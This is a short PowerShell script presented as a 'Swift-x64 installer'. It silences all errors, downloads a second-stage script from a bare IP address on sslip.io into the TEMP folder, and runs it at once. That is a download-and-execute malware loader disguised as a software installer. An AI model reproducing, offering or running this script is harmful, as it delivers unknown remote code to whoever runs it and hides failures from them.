# Swift-x64 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Swift-x64 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Swift-x64.ps1' -OutFile $p
& $p
